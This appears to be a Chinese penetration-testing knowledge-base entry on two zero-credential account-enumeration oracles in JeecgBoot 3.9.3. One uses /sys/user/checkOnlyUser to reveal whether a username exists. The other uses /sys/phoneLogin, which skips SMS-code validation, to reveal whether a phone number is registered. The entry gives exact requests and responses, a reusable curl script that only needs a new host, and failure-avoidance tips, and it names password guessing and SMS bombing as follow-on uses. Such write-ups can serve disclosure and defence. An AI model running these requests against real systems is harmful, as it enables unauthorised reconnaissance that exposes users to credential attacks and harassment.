# JeecgBoot /sys/user/checkOnlyUser + /sys/phoneLogin 零凭据双 oracle

## 前置
- 目标 JeecgBoot 3.x（本例 3.9.3，Spring Boot + Shiro/JwtFilter）。
- 真实 API 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取（本例 `/jeecgboot`；猜 `/jeecg-boot` 会命中 SPA 兜底 HTML，是典型假阳性）。
- 零账号 / 零 Cookie / 零 token / 零验证码 / 零签名。
- 通道：`curl -sk --noproxy '*'` 直连；串行 ≥1.5s。

## 0) 门基线（必做）
```
GET /<PREFIX>/sys/visitInfo
→ HTTP 200 / 93B
{"success":false,"message":"token为空!","code":401,"result":null}
```
⇒ 证明 `/sys` 大多数叶确实有 token 门；后述两叶是真实匿名放行，不是「全站不鉴权」。

## 1) 用户名存在性 oracle：checkOnlyUser
```
GET /<PREFIX>/sys/user/checkOnlyUser?username=admin
→ HTTP 200 / 100B
{"code":0,"message":"用户账号已存在","result":true,"success":false,"timestamp":...}
```
阴性对照（随机用户名）：`result:false`。
判据：`result:true` = 该用户名存在；`false` = 不存在。文案 + 布尔位双通道可分。

## 2) 手机号存在性 oracle：phoneLogin
```
POST /<PREFIX>/sys/phoneLogin
Content-Type: application/json;charset=UTF-8

{"phone":"0","smscode":"0"}
→ HTTP 200 / 111B
{"code":500,"message":"该用户不存在，请注册","result":null,"success":false}
```
- 判据：是否出现「该用户不存在，请注册」即为注册状态二分。
- 该叶在查库前**不校验验证码**（smscode 传 "0" 即落到查库分支），因此同时是在线短信码/口令尝试面。

## 三发定型（换目标只改 H/P）
```bash
H='https://<HOST>'; P='/<PREFIX>'
curl -sk --noproxy '*' "$H$P/sys/user/checkOnlyUser?username=admin"
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"phone":"0","smscode":"0"}' "$H$P/sys/phoneLogin"
curl -sk --noproxy '*' "$H$P/sys/visitInfo"     # 阴性基线：应回 token为空
```

## 与同站其它匿名叶的关系（避免重复/误判）
- kb#29208：`/sys/mLogin` 无验证码 + 用户名 oracle（登录叶）。
- kb#29209：`/advert/index/apiCallBack` Shiro anon 触发 MyBatis 异常。
- kb#29210：`/sys/thirdLogin/**` 整段 anon。
本条增量：把 oracle 从「登录叶的文案分叉」升级为两个**专用查询叶**——无需构造口令、无需 AES 加密、无副作用，并新增手机号维度。

## 常见失败原因
1. 前缀错：`/jeecg-boot` 返回 200 + 上万字节 SPA HTML，误判接口存在。
2. 走平台 mitm 代理：TLS 改写/断连 → 全阴性；必须 `--noproxy '*'`。
3. 用登录叶做对照时 password 未按 AES-128-CBC 加密（key/iv 由匿名 `GET /sys/getEncryptedString` 下发），会把 oracle 打成假阴性。
4. 目标网关层另加 WAF/验证码时，两叶可能被统一 401/403——先用 visitInfo 标定 401 基线再判断。

## 影响与边界
- 零凭据批量判定任意用户名/手机号是否注册 → 为口令验证、短信轰炸、社工提供无成本前置筛选。
- 未取得任何 token/会话；本条目不含口令爆破结果，不得夸大为账号接管。